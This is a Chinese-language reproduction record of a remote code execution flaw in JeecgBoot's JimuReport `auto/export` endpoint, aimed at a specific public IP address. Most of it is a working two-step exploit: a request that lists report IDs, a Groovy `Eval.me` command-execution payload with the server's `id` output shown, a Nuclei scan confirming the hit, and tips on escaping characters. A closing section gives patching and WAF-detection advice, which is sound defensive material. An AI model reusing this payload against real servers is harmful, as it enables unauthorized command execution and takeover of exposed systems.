# JeecgBoot 积木报表 `auto/export` 远程代码执行（RCE）复现记录

> **目标：** `http://106.55.0.78`
> **组件：** JeecgBoot + JimuReport（积木报表）
> **漏洞接口：** `POST /jeecg-boot/jmreport/auto/export`
> **复现方式：** 手工两步链式

---

## 一、获取报表 ID（Step 1）

### 请求

```http
GET /jeecg-boot/jmreport/excelQueryByTemplate?name=&pageNo=1&pageSize=10 HTTP/1.1
Host: 106.55.0.78
Accept: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.111 Safari/537.36
```

### 返回包（节选）

目标报表的关键字段：

| 字段 | 值 |
| --- | --- |
| `code` | `20240117141013` |
| `id` | `907480464532770816` |
| `name` | `主子报表循环块` |
| `type` | `984272091947253760` |
| `template` | `1` |
| `thumb` | `https://static.jeecg.com/designreport/images/未标题-1_1617266678584.png` |

完整 JSON（节选）：

```json
{
  "code": "20240117141013",
  "createBy": null,
  "id": "907480464532770816",
  "name": "主子报表循环块",
  "template": 1,
  "type": "984272091947253760",
  "thumb": "https://static.jeecg.com/designreport/images/未标题-1_1617266678584.png",
  "apiCode": null,
  "apiMethod": null,
  "apiUrl": null,
  "createTime": null,
  "cssStr": null,
  "currentSheetId": null,
  "currentSheetName": null,
  "dataList": null,
  "delFlag": null,
  "dictInfo": null,
  "isMultiSheet": null,
  "isRefresh": null,
  "jsStr": null,
  "jsonStr": null,
  "note": null,
  "pyStr": null,
  "shareViewUrl": null,
  "sheets": null,
  "status": null,
  "submitForm": null,
  "tenantId": null,
  "updateBy": null,
  "updateCount": null,
  "updateTime": null,
  "viewCount": null
}
```

> 报表 `id` 为 **18 位纯数字字符串**，即后续 Step 2 使用的报表标识。

---

## 二、导出报表触发代码执行（Step 2）

### 请求

```http
POST /jeecg-boot/jmreport/auto/export HTTP/1.1
Host: 106.55.0.78
Accept: application/json
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.111 Safari/537.36
```

请求体：

```json
{
  "reportParams": [
    {
      "id": "907480464532770816",
      "params": {
        "x": "=use groovy.util.Eval; Eval.me('throw new RuntimeException(\"id\".execute().text)')"
      },
      "exportType": "pdf"
    }
  ]
}
```

> **载荷说明：** `params` 中参数值以 `=` 开头，会被作为表达式传入引擎解析；借助 classpath 上的 `groovy.util.Eval.me` 执行 Groovy 代码，通过 `throw new RuntimeException(...)` 把命令输出带到异常信息中回显。

### 返回包

```http
HTTP/1.1 200
Server: nginx/1.18.0 (Ubuntu)
Date: Mon, 07 Sep 2026 08:57:50 GMT
Content-Type: application/json
Connection: keep-alive
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
Content-Length: 178
```

返回体（`uid= / gid=` 即为命令执行成功的直接证据）：

```json
{
  "code": 500,
  "message": "导出报表失败: uid=33(www-data) gid=33(www-data) groups=33(www-data)\n",
  "result": null,
  "success": false,
  "timestamp": 1788771470524
}
```

> **结论：** 以 `www-data` 身份成功执行 `id`，命令输出经异常信息回显，漏洞确认存在。

---

## 三、使用 Nuclei 模板自动化验证

在手工复现之外，使用本地自定义模板 `jeecgboot-XVE-2026-53510-nuclei.yaml` 一键验证。模板内置上述 **Step 1 → Step 2 两步链式逻辑**（自动枚举报表 `id` → 发送 Groovy 载荷），并以 `uid=` / `gid=` 正则提取器做命中判定。

### 执行命令

```powershell
nuclei -t jeecgboot-XVE-2026-53510-nuclei.yaml -u http://106.55.0.78/
```

### 终端输出

```text
C:\Users\Lenovo\Desktop\JeecgBoot 积木报表auto export存在远程代码执行漏洞>nuclei -t jeecgboot-XVE-2026-53510-nuclei.yaml -u http://106.55.0.78/

                     __     _
   ____  __  _______/ /__  (_)
  / __ \/ / / / ___/ / _ \/ /
 / / / / /_/ / /__/ /  __/ /
/_/ /_/\__,_/\___/_/\___/_/   v3.11.0

                projectdiscovery.io

[INF] Current nuclei version: v3.11.0 (outdated)
[INF] Current nuclei-templates version: v10.4.8 (latest)
[INF] New templates added in latest release: 112
[INF] Templates loaded for current scan: 1
[INF] Targets loaded for current scan: 1
[jeecgboot-jmreport-autoexport-rce-XVE-2026-53510:cmd] [http] [critical] http://106.55.0.78/jeecg-boot/jmreport/auto/export ["uid=33(www-data) gid=33(www-data)"]
[INF] Scan completed in 398.459ms. 1 matches found.
[INF] HTTP connections: 2 total, 1 new, 1 reused (50.0%)
```

### 验证结果

- 命中 **1 条** `critical` 结果，模板编号 `jeecgboot-jmreport-autoexport-rce-XVE-2026-53510`；
- 结果尾部 `:cmd` 即 `cmd` 提取器捕获的 **`id` 命令输出**：`uid=33(www-data) gid=33(www-data)`，与手工复现（Step 2 返回包）**完全一致**；
- 验证耗时仅 **398.459ms**，说明自动化模板可稳定、快速地复现该漏洞。

---

## 四、复现时的几个细节（踩坑记录）

1. **不是所有报表都能一步命中**
   基于 **DB 查询的报表**（如「简单条件查询报表」）会走到 `getBaseSql` 做参数表达式解析，从而触发命令；而**表单/收据类报表**（如「电子收款收据」）在取数阶段（`getDataById`）就提前抛「调用 API 失败」，不会到达表达式执行点。

2. **回显方式为“报错型回显”**
   命令输出依赖 `throw new RuntimeException(...)` 的异常信息通道带回响应体。

3. **注意特殊字符转义**
   命令中的 `&`、`|`、引号等特殊字符需要转义，避免破坏外层 JSON 结构。

---

## 五、修复与加固建议

1. **升级组件（首选）**
   将 JimuReport 升级到 **2.5.1** 及以上。若 JeecgBoot 主版本捆绑的仍是 2.5.0，需手动升级 `jimureport-spring-boot4-starter` / `jimureport-spring-boot3-starter` 到 2.5.1。

2. **收敛匿名入口**
   `/jmreport/**` 不要全局 anon 放行，为报表导出、报表列表等接口补上认证。

3. **移除 `@JimuNoLoginRequired`**
   `auto/export` 等导出接口应强制鉴权。

4. **收口表达式引擎**
   `getBaseSql` 不要对来自 HTTP queryParam 的值做 `ExpressUtil.a` 表达式解析；同时对 Aviator/FreeMarker 表达式执行沙箱做完整禁能或白名单校验。

5. **纵深防御**
   在 WAF/网关拦截 `/jeecg-boot/jmreport/auto/export` 中参数值以 `=` 开头、且包含 `groovy.util.Eval`、`.execute()`、`.class.forName` 等特征的危险请求。

6. **基线检查**
   第一时间用公开 POC 自查线上资产，并对历史日志回溯是否存在利用痕迹。
